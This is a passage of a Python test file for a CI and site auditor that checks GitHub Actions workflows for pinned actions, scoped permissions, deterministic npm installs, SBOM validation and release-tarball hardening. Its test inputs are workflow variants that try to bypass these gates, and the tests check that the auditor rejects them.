        for cmd, expected_substr in rejected_time:
            errs = _drift_mod._audit_run_script("ci.yml", "test", "Step", cmd)
            assert any(expected_substr in e for e in errs), (
                f"expected '{expected_substr}' for cmd {cmd!r}, got {errs!r}"
            )

        accepted_time = [
            "time -o /dev/null echo ok",
            "time -p -o /dev/null echo ok",
            "time -v echo ok",
            'time -f "%e" echo ok',
            "time -p echo ok",
            "time -- echo ok",
        ]
        for cmd in accepted_time:
            errs = _drift_mod._audit_run_script("ci.yml", "test", "Step", cmd)
            assert errs == [], f"unexpected errors for accepted time cmd {cmd!r}: {errs!r}"

        assert _drift_mod.check_workflows() == []


class TestGitHubPagesAndZeroCDNGate:
    """Tests for check_workflows() and check_site_no_external_cdn()."""

    def test_live_repo_check_workflows_returns_empty(self) -> None:
        """Verify live repo passes workflow gate checks."""
        errs = _drift_mod.check_workflows()
        assert errs == [], f"live repo workflow errors: {errs}"

    def test_live_repo_check_site_no_external_cdn_returns_empty(self) -> None:
        """Verify live repo passes site CDN gate checks."""
        errs = _drift_mod.check_site_no_external_cdn()
        assert errs == [], f"live repo site errors: {errs}"

    def _write_pages_yml(self, tmp_path: pathlib.Path, content: str) -> pathlib.Path:
        """Helper to write .github/workflows/pages.yml."""
        wf_dir = tmp_path / ".github" / "workflows"
        wf_dir.mkdir(parents=True, exist_ok=True)
        wf_file = wf_dir / "pages.yml"
        wf_file.write_text(textwrap.dedent(content), encoding="utf-8")
        return wf_file

    def test_pages_wf_untrusted_workflow_dispatch_inputs(self, tmp_path: pathlib.Path) -> None:
        """Reject workflow_dispatch with inputs."""
        self._write_pages_yml(tmp_path, """
            on:
              workflow_dispatch:
                inputs:
                  tag:
                    required: true
            jobs:
              build:
                runs-on: ubuntu-latest
                steps:
                  - uses: actions/checkout@v4
                  - run: npm ci
                  - run: npm run verify:dist
              deploy:
                needs: build
                runs-on: ubuntu-latest
                environment:
                  name: github-pages
                permissions:
                  pages: write
                  id-token: write
                steps:
                  - uses: actions/deploy-pages@v5
        """)
        errs = _drift_mod.check_workflows(repo_root=tmp_path)
        assert any("untrusted inputs" in e for e in errs), (
            f"expected untrusted inputs error, got {errs}"
        )

    def test_pages_wf_floating_npm_install(self, tmp_path: pathlib.Path) -> None:
        """Reject floating 'npm install' in build job."""
        self._write_pages_yml(tmp_path, """
            on:
              workflow_dispatch: {}
            jobs:
              build:
                runs-on: ubuntu-latest
                steps:
                  - uses: actions/checkout@v4
                  - run: npm install
                  - run: npm run verify:dist
              deploy:
                needs: build
                runs-on: ubuntu-latest
                environment:
                  name: github-pages
                permissions:
                  pages: write
                  id-token: write
                steps:
                  - uses: actions/deploy-pages@v5
        """)
        errs = _drift_mod.check_workflows(repo_root=tmp_path)
        assert any("prohibited floating 'npm install'" in e for e in errs), (
            f"expected npm install error, got {errs}"
        )

    def test_pages_wf_missing_npm_ci(self, tmp_path: pathlib.Path) -> None:
        """Reject missing 'npm ci' in build job."""
        self._write_pages_yml(tmp_path, """
            on:
              workflow_dispatch: {}
            jobs:
              build:
                runs-on: ubuntu-latest
                steps:
                  - uses: actions/checkout@v4
                  - run: npm run verify:dist
              deploy:
                needs: build
                runs-on: ubuntu-latest
                environment:
                  name: github-pages
                permissions:
                  pages: write
                  id-token: write
                steps:
                  - uses: actions/deploy-pages@v5
        """)
        errs = _drift_mod.check_workflows(repo_root=tmp_path)
        assert any("missing deterministic 'npm ci'" in e for e in errs), (
            f"expected npm ci error, got {errs}"
        )

    def test_pages_wf_missing_npm_run_verify_dist(self, tmp_path: pathlib.Path) -> None:
        """Reject missing 'npm run verify:dist' in build job."""
        self._write_pages_yml(tmp_path, """
            on:
              workflow_dispatch: {}
            jobs:
              build:
                runs-on: ubuntu-latest
                steps:
                  - uses: actions/checkout@v4
                  - run: npm ci
              deploy:
                needs: build
                runs-on: ubuntu-latest
                environment:
                  name: github-pages
                permissions:
                  pages: write
                  id-token: write
                steps:
                  - uses: actions/deploy-pages@v5
        """)
        errs = _drift_mod.check_workflows(repo_root=tmp_path)
        assert any("missing 'npm run verify:dist'" in e for e in errs), (
            f"expected verify:dist error, got {errs}"
        )

    def test_pages_wf_leaked_permissions_on_build(self, tmp_path: pathlib.Path) -> None:
        """Reject pages/id-token write on build job."""
        self._write_pages_yml(tmp_path, """
            on:
              workflow_dispatch: {}
            jobs:
              build:
                runs-on: ubuntu-latest
                permissions:
                  pages: write
                steps:
                  - uses: actions/checkout@v4
                  - run: npm ci
                  - run: npm run verify:dist
              deploy:
                needs: build
                runs-on: ubuntu-latest
                environment:
                  name: github-pages
                permissions:
                  pages: write
                  id-token: write
                steps:
                  - uses: actions/deploy-pages@v5
        """)
        errs = _drift_mod.check_workflows(repo_root=tmp_path)
        assert any("scoped exclusively to the deploy job" in e for e in errs), (
            f"expected leaked perms error, got {errs}"
        )

    def test_pages_wf_wrong_environment_on_deploy(self, tmp_path: pathlib.Path) -> None:
        """Reject non-github-pages environment on deploy job."""
        self._write_pages_yml(tmp_path, """
            on:
              workflow_dispatch: {}
            jobs:
              build:
                runs-on: ubuntu-latest
                steps:
                  - uses: actions/checkout@v4
                  - run: npm ci
                  - run: npm run verify:dist
              deploy:
                needs: build
                runs-on: ubuntu-latest
                environment:
                  name: production
                permissions:
                  pages: write
                  id-token: write
                steps:
                  - uses: actions/deploy-pages@v5
        """)
        errs = _drift_mod.check_workflows(repo_root=tmp_path)
        assert any("must target environment 'github-pages'" in e for e in errs), (
            f"expected env error, got {errs}"
        )

    def test_pages_wf_missing_id_token_write_on_deploy(self, tmp_path: pathlib.Path) -> None:
        """Reject missing id-token: write on deploy job."""
        self._write_pages_yml(tmp_path, """
            on:
              workflow_dispatch: {}
            jobs:
              build:
                runs-on: ubuntu-latest
                steps:
                  - uses: actions/checkout@v4
                  - run: npm ci
                  - run: npm run verify:dist
              deploy:
                needs: build
                runs-on: ubuntu-latest
                environment:
                  name: github-pages
                permissions:
                  pages: write
                steps:
                  - uses: actions/deploy-pages@v5
        """)
        errs = _drift_mod.check_workflows(repo_root=tmp_path)
        assert any("deploy job must declare" in e for e in errs), (
            f"expected id-token error, got {errs}"
        )

    def test_pages_wf_missing_pages_write_on_deploy(self, tmp_path: pathlib.Path) -> None:
        """Reject missing pages: write on deploy job."""
        self._write_pages_yml(tmp_path, """
            on:
              workflow_dispatch: {}
            jobs:
              build:
                runs-on: ubuntu-latest
                steps:
                  - uses: actions/checkout@v4
                  - run: npm ci
                  - run: npm run verify:dist
              deploy:
                needs: build
                runs-on: ubuntu-latest
                environment:
                  name: github-pages
                permissions:
                  id-token: write
                steps:
                  - uses: actions/deploy-pages@v5
        """)
        errs = _drift_mod.check_workflows(repo_root=tmp_path)
        assert any("deploy job must declare" in e for e in errs), (
            f"expected pages write error, got {errs}"
        )

    def test_pages_wf_unpinned_deploy_action(self, tmp_path: pathlib.Path) -> None:
        """Reject unpinned actions/deploy-pages action."""
        self._write_pages_yml(tmp_path, """
            on:
              workflow_dispatch: {}
            jobs:
              build:
                runs-on: ubuntu-latest
                steps:
                  - uses: actions/checkout@v4
                  - run: npm ci
                  - run: npm run verify:dist
              deploy:
                needs: build
                runs-on: ubuntu-latest
                environment:
                  name: github-pages
                permissions:
                  pages: write
                  id-token: write
                steps:
                  - uses: actions/deploy-pages@v5
        """)
        errs = _drift_mod.check_workflows(repo_root=tmp_path)
        assert any("unpinned action" in e for e in errs), (
            f"expected unpinned action error, got {errs}"
        )

    def test_site_missing_package_lock(self, tmp_path: pathlib.Path) -> None:
        """Reject missing site/package-lock.json when package.json exists."""
        site_dir = tmp_path / "site"
        site_dir.mkdir(exist_ok=True)
        (site_dir / "package.json").write_text("{}", encoding="utf-8")
        errs = _drift_mod.check_site_no_external_cdn(repo_root=tmp_path)
        assert any("missing lockfile" in e for e in errs), f"expected lockfile error, got {errs}"

    def test_site_googleapis_font(self, tmp_path: pathlib.Path) -> None:
        """Reject fonts.googleapis.com in site/src/styles/custom.css."""
        site_dir = tmp_path / "site"
        src_dir = site_dir / "src" / "styles"
        src_dir.mkdir(parents=True, exist_ok=True)
        (site_dir / "package-lock.json").write_text("{}", encoding="utf-8")
        (src_dir / "custom.css").write_text(
            "@import url('https://fonts.googleapis.com/css2?family=Roboto');",
            encoding="utf-8",
        )
        errs = _drift_mod.check_site_no_external_cdn(repo_root=tmp_path)
        assert any("prohibited external font" in e for e in errs), (
            f"expected font error, got {errs}"
        )

    def test_site_external_script(self, tmp_path: pathlib.Path) -> None:
        """Reject external <script src> in site/dist/index.html."""
        site_dir = tmp_path / "site"
        dist_dir = site_dir / "dist"
        dist_dir.mkdir(parents=True, exist_ok=True)
        (site_dir / "package-lock.json").write_text("{}", encoding="utf-8")
        (dist_dir / "index.html").write_text(
            '<script src="https://cdn.example/app.js"></script>',
            encoding="utf-8",
        )
        errs = _drift_mod.check_site_no_external_cdn(repo_root=tmp_path)
        assert any("prohibited external" in e for e in errs), (
            f"expected external script error, got {errs}"
        )

    def test_site_clean_passes(self, tmp_path: pathlib.Path) -> None:
        """Verify clean site with system fonts passes with []."""
        site_dir = tmp_path / "site"
        src_dir = site_dir / "src" / "styles"
        src_dir.mkdir(parents=True, exist_ok=True)
        dist_dir = site_dir / "dist"
        dist_dir.mkdir(parents=True, exist_ok=True)
        (site_dir / "package.json").write_text("{}", encoding="utf-8")
        (site_dir / "package-lock.json").write_text("{}", encoding="utf-8")
        (src_dir / "custom.css").write_text(
            "body { font-family: system-ui, sans-serif; }",
            encoding="utf-8",
        )
        (dist_dir / "index.html").write_text(
            '<script src="/app.js"></script>',
            encoding="utf-8",
        )
        errs = _drift_mod.check_site_no_external_cdn(repo_root=tmp_path)
        assert errs == [], f"expected clean site to pass, got {errs}"


class TestWave1BWorkflowTimeoutGoAndNpmGates:
    """Wave 1B: timeout-minutes, Go test flags, docs-site-smoke, and npm CI3-14 gates."""

    def _write_wf(self, repo: pathlib.Path, name: str, content: str) -> None:
        (repo / ".github" / "workflows" / name).write_text(
            textwrap.dedent(content), encoding="utf-8"
        )

    def test_timeout_invalid_values_rejected_and_bounds_accepted(
        self, tmp_path: pathlib.Path
    ) -> None:
        """Reject missing/bool/str/float/0/61 timeout-minutes; accept 1 and 60."""
        bad_specs = (
            ("missing", ""),
            ("bool_true", "timeout-minutes: true\n"),
            ("bool_false", "timeout-minutes: false\n"),
            ("string", 'timeout-minutes: "15"\n'),
            ("float", "timeout-minutes: 15.5\n"),
            ("zero", "timeout-minutes: 0\n"),
            ("negative", "timeout-minutes: -5\n"),
            ("over_max", "timeout-minutes: 61\n"),
        )
        for label, timeout_line in bad_specs:
            repo = _make_valid_repo(tmp_path / f"bad_{label}")
            timeout_yaml = f"                    {timeout_line}" if timeout_line else ""
            self._write_wf(
                repo,
                "probe.yml",
                f"""\
                name: Probe
                on: push
                permissions: {{}}
                jobs:
                  check:
                    runs-on: ubuntu-latest
{timeout_yaml}                    steps:
                      - run: echo ok
                """,
            )
            errs = _drift_mod.check_workflows(repo_root=repo)
            assert any("timeout-minutes" in e for e in errs), (
                f"expected timeout error for {label}, got {errs}"
            )

        for valid_val in (1, 60):
            repo = _make_valid_repo(tmp_path / f"ok_{valid_val}")
            self._write_wf(
                repo,
                "probe.yml",
                f"""\
                name: Probe
                on: push
                permissions: {{}}
                jobs:
                  check:
                    runs-on: ubuntu-latest
                    timeout-minutes: {valid_val}
                    steps:
                      - run: echo ok
                """,
            )
            assert _drift_mod.check_workflows(repo_root=repo) == []

    def test_go_test_flags_enforced_across_ci_rehearsal_and_release(
        self, tmp_path: pathlib.Path
    ) -> None:
        """Reject missing -p 4, -p override, missing/zero -timeout, and negated go test."""
        for wf_name in ("ci.yml", "release-rehearsal.yml", "release.yml"):
            cases = (
                ("go test -count=1 ./...", "-p 4"),
                ("go test -count=1 -p 4 -p 16 -timeout 10m ./...", "-p 4"),
                ("go test -count=1 -p 4 ./...", "-timeout"),
                ("go test -count=1 -p 4 -timeout 0 ./...", "-timeout"),
                ("go test -count=1 -p 4 -timeout 0s ./...", "-timeout"),
            )
            for idx, (replacement, expected_substr) in enumerate(cases):
                repo = _make_valid_repo(tmp_path / f"{wf_name}_{idx}")
                wf_path = repo / ".github" / "workflows" / wf_name
                orig = wf_path.read_text(encoding="utf-8")
                mutated = orig.replace("go test -count=1 -p 4 -timeout 10m ./...", replacement, 1)
                assert mutated != orig
                wf_path.write_text(mutated, encoding="utf-8")
                errs = _drift_mod.check_workflows(repo_root=repo)
                assert any(expected_substr in e for e in errs), (
                    f"{wf_name} ({replacement!r}): expected {expected_substr!r}, got {errs}"
                )

            repo_neg = _make_valid_repo(tmp_path / f"{wf_name}_neg")
            wf_path = repo_neg / ".github" / "workflows" / wf_name
            orig = wf_path.read_text(encoding="utf-8")
            mutated = orig.replace(
                "go test -count=1 -p 4 -timeout 10m ./...",
                "! go test -count=1 -p 4 -timeout 10m ./...",
            ).replace(
                "go test -count=1 -race -p 4 -timeout 10m ./...",
                "false || go test -count=1 -race -p 4 -timeout 10m ./...",
            )
            assert mutated != orig
            wf_path.write_text(mutated, encoding="utf-8")
            errs = _drift_mod.check_workflows(repo_root=repo_neg)
            assert any("missing unconditional" in e for e in errs), (
                f"{wf_name}: expected negated go test rejection, got {errs}"
            )

    def test_docs_site_smoke_and_needs_enforced_in_ci_and_rehearsal(
        self, tmp_path: pathlib.Path
    ) -> None:
        """Reject missing docs-site-smoke job or missing docs-site-smoke in build needs."""
        for wf_name, build_needs_orig, build_needs_mut in (
            ("ci.yml", "needs: [go-test-matrix, docs-site-smoke]", "needs: [go-test-matrix]"),
            (
                "release-rehearsal.yml",
                "needs: [test-go, docs-site-smoke]",
                "needs: [test-go]",
            ),
        ):
            repo_needs = _make_valid_repo(tmp_path / f"{wf_name}_needs")
            wf_path = repo_needs / ".github" / "workflows" / wf_name
            orig = wf_path.read_text(encoding="utf-8")
            mutated = orig.replace(build_needs_orig, build_needs_mut)
            assert mutated != orig
            wf_path.write_text(mutated, encoding="utf-8")
            errs = _drift_mod.check_workflows(repo_root=repo_needs)
            assert any("must list 'docs-site-smoke' in 'needs'" in e for e in errs), errs

            repo_job = _make_valid_repo(tmp_path / f"{wf_name}_nojob")
            wf_path = repo_job / ".github" / "workflows" / wf_name
            orig = wf_path.read_text(encoding="utf-8")
            mutated = orig.replace("  docs-site-smoke:\n", "  docs-renamed:\n")
            assert mutated != orig
            wf_path.write_text(mutated, encoding="utf-8")
            errs = _drift_mod.check_workflows(repo_root=repo_job)
            assert any("missing required 'docs-site-smoke' job" in e for e in errs), errs

    def test_pages_and_docs_npm_leading_flags_and_credit_hardening(
        self, tmp_path: pathlib.Path
    ) -> None:
        """CI3-14: unwrap list(cmd.words), skip npm flags, reject negated/fallback/if-present."""
        floating_cases = (
            ("env ASTRO_TELEMETRY_DISABLED=1 npm --prefix site install", "prohibited floating"),
            ("npm --prefix=site it", "prohibited floating"),
            ("npm -C site install-test", "prohibited floating"),
            ("npm --no-fund --prefix site add foo", "prohibited floating"),
            ("npm --prefix site update", "prohibited floating"),
            ("npm --silent --prefix site ci", "prohibited npm flag"),
        )
        for idx, (cmd_line, expected_err) in enumerate(floating_cases):
            repo = _make_valid_repo(tmp_path / f"float_{idx}")
            self._write_wf(
                repo,
                "pages.yml",
                f"""\
                name: Pages
                on:
                  workflow_dispatch: {{}}
                permissions: {{}}
                jobs:
                  build:
                    runs-on: ubuntu-latest
                    timeout-minutes: 15
                    permissions:
                      contents: read
                    steps:
                      - shell: bash
                        run: |
                          {cmd_line}
                          npm ci
                          npm run build
                          npm run verify:dist
                  deploy:
                    needs: build
                    runs-on: ubuntu-latest
                    timeout-minutes: 10
                    environment:
                      name: github-pages
                    permissions:
                      pages: write
                      id-token: write
                    steps:
                      - uses: actions/deploy-pages@368f82528645a54fb793d4d04e342629a3f51346
                """,
            )
            errs = _drift_mod.check_workflows(repo_root=repo)
            assert any(expected_err in e for e in errs), (
                f"{cmd_line!r}: expected {expected_err!r}, got {errs}"
            )

        bypass_cases = (
            ("! npm ci\nnpm run build\nnpm run verify:dist", "missing deterministic 'npm ci'"),
            (
                "false || npm ci\nnpm run build\nnpm run verify:dist",
                "missing deterministic 'npm ci'",
            ),
            ("npm ci\nnpm run build\n! npm run verify:dist", "missing 'npm run verify:dist'"),
            (
                "npm ci\nnpm run build\nfalse || npm run verify:dist",
                "missing 'npm run verify:dist'",
            ),
            (
                "f() { npm ci; npm run build; npm run verify:dist; }",
                "missing deterministic 'npm ci'",
            ),
            (
                "npm ci\nnpm run build\nnpm run --if-present verify:dist",
                "prohibited npm run flag",
            ),
        )
        for idx, (script_body, expected_substr) in enumerate(bypass_cases):
            repo = _make_valid_repo(tmp_path / f"bypass_{idx}")
            indented = textwrap.indent(script_body, "                          ")
            self._write_wf(
                repo,
                "pages.yml",
                f"""\
                name: Pages
                on:
                  workflow_dispatch: {{}}
                permissions: {{}}
                jobs:
                  build:
                    runs-on: ubuntu-latest
                    timeout-minutes: 15
                    permissions:
                      contents: read
                    steps:
                      - shell: bash
                        run: |
{indented}
                  deploy:
                    needs: build
                    runs-on: ubuntu-latest
                    timeout-minutes: 10
                    environment:
                      name: github-pages
                    permissions:
                      pages: write
                      id-token: write
                    steps:
                      - uses: actions/deploy-pages@368f82528645a54fb793d4d04e342629a3f51346
                """,
            )
            errs = _drift_mod.check_workflows(repo_root=repo)
            assert any(expected_substr in e for e in errs), (
                f"{script_body!r}: expected {expected_substr!r}, got {errs}"
            )

        repo_ok = _make_valid_repo(tmp_path / "npm_prefix_ok")
        self._write_wf(
            repo_ok,
            "pages.yml",
            """\
            name: Pages
            on:
              workflow_dispatch: {}
            permissions: {}
            jobs:
              build:
                runs-on: ubuntu-latest
                timeout-minutes: 15
                permissions:
                  contents: read
                steps:
                  - name: Setup Node.js
                    uses: actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce
                    with:
                      node-version: "24"
                  - shell: bash
                    run: |
                      npm --prefix site ci --no-fund --no-audit
                      npm --prefix site run build
                      npm --prefix site run verify:dist
                  - name: Upload artifact
                    uses: actions/upload-pages-artifact@184611a949513b20f61dfa428290541c8711cfdf
                    with:
                      path: site/dist
              deploy:
                needs: build
                runs-on: ubuntu-latest
                timeout-minutes: 10
                environment:
                  name: github-pages
                permissions:
                  pages: write
                  id-token: write
                steps:
                  - uses: actions/deploy-pages@368f82528645a54fb793d4d04e342629a3f51346
            """,
        )
        assert _drift_mod.check_workflows(repo_root=repo_ok) == []


class TestWave1BSbomTarballSmokeAndScanGates:
    """Wave 1B: SBOM AST/order, PR paths, tarball, anchored smoke grep, demo/site scans."""

    def test_sbom_ast_bypasses_and_sha256sums_ordering_rejected(
        self, tmp_path: pathlib.Path
    ) -> None:
        """Reject comment spoofs, print-only/exit-0/if-False, negated/cmd-subst, wrong order."""
        valid_sbom_block = (
            "      - name: Verify non-empty SBOMs\n"
            "        shell: bash\n"
            "        run: |\n"
            "          python3 - <<'PY'\n"
            "          import json, pathlib\n"
            '          cdx_p = pathlib.Path("release-assets/pqcmap-v1.2.3.cdx.json")\n'
            '          spdx_p = pathlib.Path("release-assets/pqcmap-v1.2.3.spdx.json")\n'
            '          cdx = json.loads(cdx_p.read_text(encoding="utf-8"))\n'
            '          spdx = json.loads(spdx_p.read_text(encoding="utf-8"))\n'
            '          if cdx.get("bomFormat") != "CycloneDX" or not cdx.get("components"):\n'
            '              raise SystemExit("invalid CycloneDX SBOM")\n'
            '          if not spdx.get("spdxVersion") or not spdx.get("packages"):\n'
            '              raise SystemExit("invalid SPDX SBOM")\n'
            "          PY\n"
        )
        spoof_blocks = (
            (
                "missing",
                "",
            ),
            (
                "shell_comment",
                "      - name: Verify non-empty SBOMs\n"
                "        shell: bash\n"
                "        run: |\n"
                "          # bomFormat CycloneDX components spdxVersion packages\n"
                "          # .cdx.json .spdx.json\n"
                "          true\n",
            ),
            (
                "python_comment",
                "      - name: Verify non-empty SBOMs\n"
                "        shell: bash\n"
                "        run: |\n"
                "          python3 - <<'PY'\n"
                "          import json\n"
                "          # json.loads .cdx.json .spdx.json bomFormat CycloneDX components\n"
                "          # spdxVersion packages raise SystemExit('bad')\n"
                "          PY\n",
            ),
            (
                "print_only",
                "      - name: Verify non-empty SBOMs\n"
                "        shell: bash\n"
                "        run: |\n"
                "          python3 - <<'PY'\n"
                "          import json\n"
                '          json.loads("{}")\n'
                '          print(".cdx.json", ".spdx.json", "bomFormat", "CycloneDX",\n'
                '                "components", "spdxVersion", "packages")\n'
                "          PY\n",
            ),
            (
                "sys_exit_zero",
                valid_sbom_block.replace(
                    'raise SystemExit("invalid CycloneDX SBOM")',
                    "raise SystemExit(0)",
                ),
            ),
            (
                "if_false",
                valid_sbom_block.replace(
                    'if cdx.get("bomFormat") != "CycloneDX" or not cdx.get("components"):',
                    'if False and (cdx.get("bomFormat") != "CycloneDX"'
                    ' or not cdx.get("components")):',
                ),
            ),
            (
                "negated",
                valid_sbom_block.replace("python3 - <<'PY'", "! python3 - <<'PY'"),
            ),
            (
                "or_fallback",
                valid_sbom_block.replace("python3 - <<'PY'", "false || python3 - <<'PY'"),
            ),
            (
                "cmd_subst",
                valid_sbom_block.replace(
                    "python3 - <<'PY'",
                    "echo \"$(python3 - <<'PY'",
                ).replace("          PY\n", "          PY\n          )\"\n"),
            ),
        )
        for label, replacement in spoof_blocks:
            repo = _make_valid_repo(tmp_path / f"sbom_{label}")
            wf_path = repo / ".github" / "workflows" / "release.yml"
            orig = wf_path.read_text(encoding="utf-8")
            assert valid_sbom_block in orig, f"fixture mismatch for {label}"
            mutated = orig.replace(valid_sbom_block, replacement, 1)
            assert mutated != orig
            wf_path.write_text(mutated, encoding="utf-8")
            errs = _drift_mod.check_workflows(repo_root=repo)
            assert any("missing fail-closed non-empty CycloneDX & SPDX" in e for e in errs), (
                f"{label}: expected SBOM validation error, got {errs}"
            )

        # Ordering violation: SBOM validation placed AFTER SHA256SUMS in release & rehearsal
        for wf_name, sign_header, sbom_marker in (
            ("release.yml", "      - name: Sign\n", "release-assets/pqcmap-v1.2.3"),
            (
                "release-rehearsal.yml",
                "      - name: Sign dry-run\n",
                "release-bundle/pqcmap-v1.2.3",
            ),
        ):
            repo_ord = _make_valid_repo(tmp_path / f"order_{wf_name}")
            wf_path = repo_ord / ".github" / "workflows" / wf_name
            orig = wf_path.read_text(encoding="utf-8")
            sbom_block = valid_sbom_block.replace("release-assets/pqcmap-v1.2.3", sbom_marker)
            assert sbom_block in orig
            without_sbom = orig.replace(sbom_block, "", 1)
            # Place SBOM verification right after the Sign step (before smoke-test-artifacts)
            smoke_hdr = "  smoke-test-artifacts:\n"
            assert smoke_hdr in without_sbom
            reordered = without_sbom.replace(smoke_hdr, sbom_block + smoke_hdr, 1)
            assert sign_header in reordered
            wf_path.write_text(reordered, encoding="utf-8")
            errs = _drift_mod.check_workflows(repo_root=repo_ord)
            assert any("strictly before" in e for e in errs), (
                f"{wf_name}: expected strictly-before-SHA256SUMS error, got {errs}"
            )

    def test_rehearsal_expanded_pr_paths_required(self, tmp_path: pathlib.Path) -> None:
        """Reject removal of any of the 8 newly added release-rehearsal pull_request.paths."""
        new_paths = (
            "lab/**",
            "lab/simulators/**",
            "lab/configs/**",
            "analyzer/tests/**",
            "scripts/**",
            "docs/**",
            "assets/**",
            "site/**",
            "README.md",
            "SECURITY.md",
            "LICENSE",
        )
        for idx, req_path in enumerate(new_paths):
            repo = _make_valid_repo(tmp_path / f"prpath_{idx}")
            wf_path = repo / ".github" / "workflows" / "release-rehearsal.yml"
            orig = wf_path.read_text(encoding="utf-8")
            line = f'      - "{req_path}"\n'
            assert line in orig
            wf_path.write_text(orig.replace(line, "", 1), encoding="utf-8")
            errs = _drift_mod.check_workflows(repo_root=repo)
            assert any(f"on.pull_request.paths must include {req_path!r}" in e for e in errs), (
                f"missing {req_path!r} error, got {errs}"
            )

    def test_release_tarball_modes_and_owner_normalization_enforced(
        self, tmp_path: pathlib.Path
    ) -> None:
        """CI3-15: reject missing/overridden owner/group/numeric-owner or chmod 0755/0644."""
        tar_cases = (
            ("--owner=0", "--owner=1000"),
            ("--group=0", "--group=1000"),
            ("--numeric-owner", ""),
            ("--owner=0", "--owner=0 --owner=1000"),
            ('chmod 0755 "$stage/pqcmap"', 'chmod 0644 "$stage/pqcmap"'),
            ('chmod 0644 "$stage/LICENSE" "$stage/README.md"', 'chmod 0644 "$stage/LICENSE"'),
            (
                'chmod 0644 "$stage/LICENSE" "$stage/README.md"',
                'chmod 0600 "$stage/LICENSE" "$stage/README.md"',
            ),
        )
        for wf_name in ("release.yml", "release-rehearsal.yml"):
            for idx, (old, new) in enumerate(tar_cases):
                repo = _make_valid_repo(tmp_path / f"tar_{wf_name}_{idx}")
                wf_path = repo / ".github" / "workflows" / wf_name
                orig = wf_path.read_text(encoding="utf-8")
                mutated = orig.replace(old, new, 1)
                assert mutated != orig
                wf_path.write_text(mutated, encoding="utf-8")
                errs = _drift_mod.check_workflows(repo_root=repo)
                assert any("release tar creation" in e for e in errs), (
                    f"{wf_name} ({old!r}->{new!r}): expected tar error, got {errs}"
                )

            # Placing chmod 0644 AFTER tar must fail
            repo_after = _make_valid_repo(tmp_path / f"tar_after_{wf_name}")
            wf_path = repo_after / ".github" / "workflows" / wf_name
            orig = wf_path.read_text(encoding="utf-8")
            chmod_line = '          chmod 0644 "$stage/LICENSE" "$stage/README.md"\n'
            assert chmod_line in orig
            mutated = orig.replace(chmod_line, "", 1).replace(
                "pqcmap LICENSE README.md\n",
                "pqcmap LICENSE README.md\n" + chmod_line,
                1,
            )
            assert mutated != orig
            wf_path.write_text(mutated, encoding="utf-8")
            errs = _drift_mod.check_workflows(repo_root=repo_after)
            assert any("preceded by explicit" in e for e in errs), (
                f"{wf_name}: expected chmod-before-tar error, got {errs}"
            )

    def test_smoke_version_anchored_fixed_grep_enforced(
        self, tmp_path: pathlib.Path
    ) -> None:
        """CI3-16: reject unanchored grep -q, missing trailing space, -E, -v, negation, pipe-out."""
        grep_cases = (
            (
                '"./extracted/$BIN_NAME" version | grep -Fq "pqcmap ${VERSION} "',
                '"./extracted/$BIN_NAME" version | grep -q "pqcmap $VERSION"',
            ),
            (
                '"./extracted/$BIN_NAME" version | grep -Fq "pqcmap ${VERSION} "',
                '"./extracted/$BIN_NAME" version | grep -Fq "pqcmap ${VERSION}"',
            ),
            (
                '"./extracted/$BIN_NAME" version | grep -Fq "pqcmap ${VERSION} "',
                '"./extracted/$BIN_NAME" version | grep -Fq -E "pqcmap ${VERSION} "',
            ),
            (
                '"./extracted/$BIN_NAME" version | grep -Fq "pqcmap ${VERSION} "',
                '"./extracted/$BIN_NAME" version | grep -Fqv "pqcmap ${VERSION} "',
            ),
            (
                '"./extracted/$BIN_NAME" version | grep -Fq "pqcmap ${VERSION} "',
                '! "./extracted/$BIN_NAME" version | grep -Fq "pqcmap ${VERSION} "',
            ),
            (
                '"./extracted/$BIN_NAME" version | grep -Fq "pqcmap ${VERSION} "',
                '"./extracted/$BIN_NAME" version | grep -Fq "pqcmap ${VERSION} " | cat',
            ),
        )
        for wf_name in ("release.yml", "release-rehearsal.yml"):
            for idx, (old, new) in enumerate(grep_cases):
                repo = _make_valid_repo(tmp_path / f"grep_{wf_name}_{idx}")
                wf_path = repo / ".github" / "workflows" / wf_name
                orig = wf_path.read_text(encoding="utf-8")
                mutated = orig.replace(old, new, 1)
                assert mutated != orig
                wf_path.write_text(mutated, encoding="utf-8")
                errs = _drift_mod.check_workflows(repo_root=repo)
                assert any("version smoke check" in e for e in errs), (
                    f"{wf_name} ({new!r}): expected smoke grep error, got {errs}"
                )

    def test_demo_sh_suppression_detected_and_markdown_prose_ignored(
        self, tmp_path: pathlib.Path
    ) -> None:
        """CI3-12: scan docs/demo/*.sh for suppressions without false-triggering on Markdown."""
        repo = _make_valid_repo(tmp_path)
        demo_dir = repo / "docs" / "demo"
        demo_dir.mkdir(parents=True, exist_ok=True)
        sc_directive = "#" + " shellcheck " + "disable=SC2034"
        (demo_dir / "notes.md").write_text(
            f"Do not add `{sc_directive}` in shell scripts.\n",
            encoding="utf-8",
        )
        assert _drift_mod.check_suppressions_and_links(repo_root=repo) == []

        (demo_dir / "demo-env.sh").write_text(
            f"#!/usr/bin/env bash\n{sc_directive}\nFOO=bar\n",
            encoding="utf-8",
        )
        errs = _drift_mod.check_suppressions_and_links(repo_root=repo)
        assert any("docs/demo/demo-env.sh:2: prohibited suppression token" in e for e in errs), errs

    def test_site_legacy_slug_detected_and_generated_dirs_skipped(
        self, tmp_path: pathlib.Path
    ) -> None:
        """CI3-12: scan site/ for legacy slug while skipping node_modules, .astro, and dist."""
        repo = _make_valid_repo(tmp_path)
        for skipped_rel in (
            "site/node_modules/pkg/index.js",
            "site/.astro/types.d.ts",
            "site/dist/index.html",
        ):
            p = repo / skipped_rel
            p.parent.mkdir(parents=True, exist_ok=True)
            p.write_text(f"// {LEGACY_ORG_SLUG}\n", encoding="utf-8")
        assert (
            _drift_mod.check_org_and_version_drift(canonical=SYNTH_VERSION, repo_root=repo) == []
        )

        src_page = repo / "site" / "src" / "pages" / "index.mdx"
        src_page.parent.mkdir(parents=True, exist_ok=True)
        src_page.write_text(f"See https://{LEGACY_ORG_SLUG}\n", encoding="utf-8")
        errs = _drift_mod.check_org_and_version_drift(canonical=SYNTH_VERSION, repo_root=repo)
        assert any(
            "site/src/pages/index.mdx:1: stale legacy repository slug" in e for e in errs
        ), errs


class TestPhase2Round1B01B02B03:
    """Round 1 Phase 2: B-01 npm/docs, B-02 shell creditability, B-03 go test/matrix."""

    def test_b01_closed_npm_allowlist_and_docs_smoke_hardening(
        self, tmp_path: pathlib.Path
    ) -> None:
        """B-01: closed npm allowlist, banned pkg mgrs, strict order, docs-site-smoke."""
